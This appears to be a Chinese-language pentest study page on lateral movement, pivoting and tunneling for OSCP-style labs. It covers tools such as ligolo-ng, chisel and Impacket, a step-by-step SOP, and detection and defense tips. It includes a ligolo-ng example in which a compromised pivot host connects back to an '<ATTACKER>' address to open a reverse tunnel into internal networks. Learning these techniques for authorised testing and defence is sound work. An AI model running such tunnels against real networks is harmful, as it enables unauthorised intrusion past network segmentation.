# 橫向移動 / Lateral Movement、Pivoting、Tunneling

> **僅限授權、且交戰規則允許橫向與穿透網段的範圍。** 穿透分段控制可能繞過防線，務必在 RoE 內。見 [`../DISCLAIMER.md`](../DISCLAIMER.md)。

多網段的 OSCP 考試與企業攻防靶場，沒有可用的 pivot（以已控主機為跳板打進打不到的網段）就解不開。這是學習者最常卡的一關。

## 工具 / Tools

| 工具 | 用途 | 連結 |
|---|---|---|
| **ligolo-ng** | 以 TUN 介面做反向通道，像「接上內網網卡」 | [github](https://github.com/nicocha30/ligolo-ng) |
| **chisel** | 快速 TCP/SOCKS over HTTP 隧道 | [github](https://github.com/jpillora/chisel) |
| **sshuttle** | 用 SSH 當 VPN（需目標有 Python） | [github](https://github.com/sshuttle/sshuttle) |
| **proxychains-ng** | 讓一般工具走 SOCKS 代理 | [github](https://github.com/rofl0r/proxychains-ng) |
| **socat / SSH** | `-L/-R/-D` 埠轉送與 SOCKS | 內建 |
| **Impacket exec** | `psexec/wmiexec/smbexec/atexec` 遠端執行 | [github](https://github.com/fortra/impacket) |
| **NetExec** | PtH / 批次執行橫向 | [github](https://github.com/Pennyw0rth/NetExec) |

## 怎麼選 / Decision table

| 情境 | 首選 | 原因 |
|---|---|---|
| 目標是 Linux、有 SSH | sshuttle 或 SSH `-D` | 最乾淨、免落地 |
| 只有 web/受限 shell | chisel | 單一執行檔、over HTTP |
| 要「整段內網」都可達、多層 | ligolo-ng | TUN 介面、體驗最好 |
| 已有憑證、要在 Windows 間跳 | Impacket/NetExec | 直接遠端執行 |

## SOP

```
1. 判斷跳板：ip a / ipconfig、route、arp -a 找雙網卡與鄰居網段
2. 建通道：
   - ligolo-ng：agent 連回 proxy，ifconfig 建 TUN，加 route 到內網段
   - chisel：server 開 reverse SOCKS，client 連回
3. 設 proxychains（socks5 127.0.0.1:1080），讓 nmap/nxc 走代理
4. 對新網段重做列舉（見 enumeration.md）
5. 需要時雙層 pivot：第二台再開一條通道，串接 route
```

範例（ligolo-ng）：

```bash
# 攻擊機
./proxy -selfcert
# 目標跳板
./agent -connect <ATTACKER>:11601
# proxy 介面內：建 TUN、加內網路由
session; ifconfig; # 另在系統加 route
sudo ip route add 10.10.20.0/24 dev ligolo
```

## 實驗室走查 / Lab walkthrough

- HTB Pro Labs（Dante、Zephyr）、TryHackMe「Wreath」「Holo」皆為多網段 pivot 練習。
- 練法：刻意不用 Metasploit 的 autoroute，改手動以 ligolo/chisel + proxychains 打到第二、第三層網段，熟悉路由與 SOCKS 的對應。

## 偵測 / 防禦對應

- 異常的長連線、單主機對多內部主機的連線扇出、非標準埠的加密通道。
- 強化：嚴格網段切割（east-west 防火牆）、限制 SMB/WinRM 橫向、監控 `psexec`/`wmiexec` 特徵（服務建立 7045、`ADMIN$` 存取）。

## 深入 / Go deeper

- [HackTricks — Tunneling and Port Forwarding](https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding)
- [Ligolo-ng 文件](https://github.com/nicocha30/ligolo-ng/wiki)
